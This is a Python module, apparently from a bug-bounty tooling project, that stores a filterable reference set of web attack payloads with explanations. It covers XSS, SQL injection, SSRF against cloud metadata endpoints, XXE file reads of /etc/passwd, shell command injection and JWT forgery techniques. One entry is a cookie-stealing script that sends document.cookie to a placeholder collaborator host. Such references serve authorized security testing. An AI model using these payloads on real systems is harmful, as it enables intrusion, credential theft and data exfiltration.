"""
Payload generator: a curated, filterable reference set of common test
payloads for the vulnerability classes recon tools in this project
most often flag (XSS, SQLi, SSRF, XXE, command injection, IDOR/auth
bypass patterns, JWT attacks).

Deliberately a curated reference, not an exhaustive exploit dump —
the goal is fast recall of well-known starting points during
authorized testing, organized by injection context, not a payload
firehose. Each entry documents WHY it works, since that's what
actually helps a hunter adapt it to a real target instead of copy
pasting blind.
"""

from typing import List, Dict, Optional

# Each payload: {"payload": str, "context": str, "note": str, "tags": [...]}
PAYLOADS: Dict[str, List[Dict]] = {
    "xss": [
        {"payload": "<script>alert(1)</script>", "context": "html-body",
         "note": "Baseline confirmation payload — proves script execution in an unescaped HTML body context.",
         "tags": ["script-tag", "basic"]},
        {"payload": "<img src=x onerror=alert(1)>", "context": "html-body",
         "note": "No <script> tag — useful when script tags are stripped but other elements/attributes aren't.",
         "tags": ["no-script", "attribute-event"]},
        {"payload": "<svg onload=alert(1)>", "context": "html-body",
         "note": "Another no-script-tag vector; SVG's onload fires without user interaction.",
         "tags": ["no-script", "attribute-event"]},
        {"payload": "\" onmouseover=\"alert(1)", "context": "html-attribute",
         "note": "Breaks out of a double-quoted HTML attribute value to inject a new event handler.",
         "tags": ["attribute-breakout", "no-script"]},
        {"payload": "javascript:alert(1)", "context": "href-attribute",
         "note": "For contexts where user input lands in an href/src — no HTML injection needed at all.",
         "tags": ["no-script", "url-scheme"]},
        {"payload": "';alert(1);//", "context": "javascript-string",
         "note": "Breaks out of a single-quoted JS string literal embedded directly in a <script> block.",
         "tags": ["js-context"]},
        {"payload": "<script>fetch('https://YOUR-COLLABORATOR/?c='+document.cookie)</script>", "context": "html-body",
         "note": "Cookie-exfiltration PoC for demonstrating real impact beyond alert(1) in a report.",
         "tags": ["impact-poc", "exfiltration"]},
    ],
    "sqli": [
        {"payload": "' OR '1'='1", "context": "string-param",
         "note": "Classic auth-bypass / boolean-true injection into a quoted string parameter.",
         "tags": ["boolean-based", "auth-bypass"]},
        {"payload": "' OR SLEEP(5)-- -", "context": "string-param",
         "note": "Time-based blind confirmation — a 5s delay on response confirms injection with no visible output needed.",
         "tags": ["time-based", "blind"]},
        {"payload": "1 UNION SELECT NULL,NULL,NULL-- -", "context": "numeric-param",
         "note": "Column-count discovery starting point for UNION-based extraction — adjust NULL count to match.",
         "tags": ["union-based"]},
        {"payload": "'; WAITFOR DELAY '0:0:5'--", "context": "string-param",
         "note": "MSSQL-specific time-based blind variant.",
         "tags": ["time-based", "blind", "mssql"]},
        {"payload": "' AND 1=CONVERT(int,(SELECT @@version))--", "context": "string-param",
         "note": "Error-based extraction via type conversion — leaks data in the resulting DB error message.",
         "tags": ["error-based", "mssql"]},
    ],
    "idor": [
        {"payload": "N/A — methodology, not a string payload", "context": "any",
         "note": "Create two accounts (A and B). For every endpoint taking an ID (order, invoice, profile, message), authenticate as A and request B's ID. Test sequential IDs AND any UUID/token-based IDs — UUIDs reduce guessability but don't fix a missing authorization check.",
         "tags": ["methodology", "auth-bypass"]},
        {"payload": "Change the HTTP method (GET→POST, POST→PUT) on the same ID", "context": "any",
         "note": "Authorization checks are sometimes only implemented on one HTTP verb for a given route.",
         "tags": ["method-mismatch"]},
        {"payload": "Try the ID as an array/object wrapper, e.g. id[]=123 or id={\"id\":123}", "context": "json-body",
         "note": "Some authorization middleware only inspects the top-level expected type and misses wrapped/array variants.",
         "tags": ["type-confusion"]},
    ],
    "ssrf": [
        {"payload": "http://169.254.169.254/latest/meta-data/", "context": "url-param",
         "note": "AWS instance metadata endpoint — highest-impact SSRF target, can leak IAM credentials.",
         "tags": ["cloud-metadata", "aws"]},
        {"payload": "http://metadata.google.internal/computeMetadata/v1/", "context": "url-param",
         "note": "GCP metadata equivalent — requires the Metadata-Flavor: Google header on the actual request, which SSRF via a server-side fetch often supplies automatically.",
         "tags": ["cloud-metadata", "gcp"]},
        {"payload": "http://[::1]:80/", "context": "url-param",
         "note": "IPv6 loopback — bypasses naive blocklists that only filter 127.0.0.1/localhost as strings.",
         "tags": ["filter-bypass", "ipv6"]},
        {"payload": "http://0177.0.0.1/", "context": "url-param",
         "note": "Octal-encoded 127.0.0.1 — another common blocklist bypass for loopback filtering.",
         "tags": ["filter-bypass", "encoding"]},
        {"payload": "http://your-oob-collaborator-domain/", "context": "url-param",
         "note": "For blind SSRF (no response body returned) — confirms the request fired via out-of-band DNS/HTTP callback.",
         "tags": ["blind", "oob"]},
    ],
    "xxe": [
        {"payload": "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>",
         "context": "xml-body",
         "note": "Classic external entity file-read — confirms XXE and local file disclosure in one shot.",
         "tags": ["file-read"]},
        {"payload": "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY % x SYSTEM \"http://your-oob-collaborator/\">%x;]>",
         "context": "xml-body",
         "note": "Out-of-band variant for blind XXE where no entity content is reflected in the response.",
         "tags": ["blind", "oob"]},
    ],
    "cmdi": [
        {"payload": "; id", "context": "shell-param",
         "note": "Classic command chaining — works when input is passed unsanitized into a shell invocation.",
         "tags": ["chaining"]},
        {"payload": "$(id)", "context": "shell-param",
         "note": "Command substitution — works even when ';' or '|' are filtered but backticks/$() aren't.",
         "tags": ["substitution", "filter-bypass"]},
        {"payload": "|| ping -c 3 your-collaborator-domain", "context": "shell-param",
         "note": "Blind confirmation via timing/out-of-band DNS when no command output is reflected.",
         "tags": ["blind", "oob"]},
    ],
    "jwt": [
        {"payload": "Change 'alg' to 'none', strip the signature entirely", "context": "jwt-header",
         "note": "Confirms whether the server actually enforces signature verification at all.",
         "tags": ["alg-none"]},
        {"payload": "Re-sign an RS256 token as HS256, using the server's known RSA public key as the HMAC secret",
         "context": "jwt-header",
         "note": "The classic algorithm-confusion attack — only works if the server accepts either alg for the same key material.",
         "tags": ["alg-confusion"]},
        {"payload": "Strip or extend the 'exp' claim", "context": "jwt-payload",
         "note": "Tests whether expiry is actually validated server-side, not just present in the token structure.",
         "tags": ["expiry"]},
    ],
}

VULN_CLASSES = list(PAYLOADS.keys())


def get_payloads(vuln_class: str, context: Optional[str] = None,
                  exclude_tags: Optional[List[str]] = None,
                  include_tags: Optional[List[str]] = None) -> List[Dict]:
    """Filterable payload lookup.

    - context: only return payloads tagged for this injection context
      (e.g. "html-body", "url-param"). None/"any" returns all contexts.
    - exclude_tags: drop any payload carrying one of these tags (e.g.
      exclude_tags=["script-tag"] for "no <script> please").
    - include_tags: only keep payloads carrying at least one of these
      tags (e.g. include_tags=["blind"] for blind-only variants).
    """
    vuln_class = (vuln_class or "").strip().lower()
    entries = PAYLOADS.get(vuln_class, [])

    def matches(entry):
        if context and context.lower() not in ("any", "") and entry["context"].lower() != context.lower():
            return False
        tags = set(t.lower() for t in entry.get("tags", []))
        if exclude_tags and tags.intersection(t.lower() for t in exclude_tags):
            return False
        if include_tags and not tags.intersection(t.lower() for t in include_tags):
            return False
        return True

    return [e for e in entries if matches(e)]


def list_contexts(vuln_class: str) -> List[str]:
    entries = PAYLOADS.get((vuln_class or "").strip().lower(), [])
    seen = []
    for e in entries:
        if e["context"] not in seen:
            seen.append(e["context"])
    return seen


def list_tags(vuln_class: str) -> List[str]:
    entries = PAYLOADS.get((vuln_class or "").strip().lower(), [])
    seen = set()
    for e in entries:
        seen.update(e.get("tags", []))
    return sorted(seen)
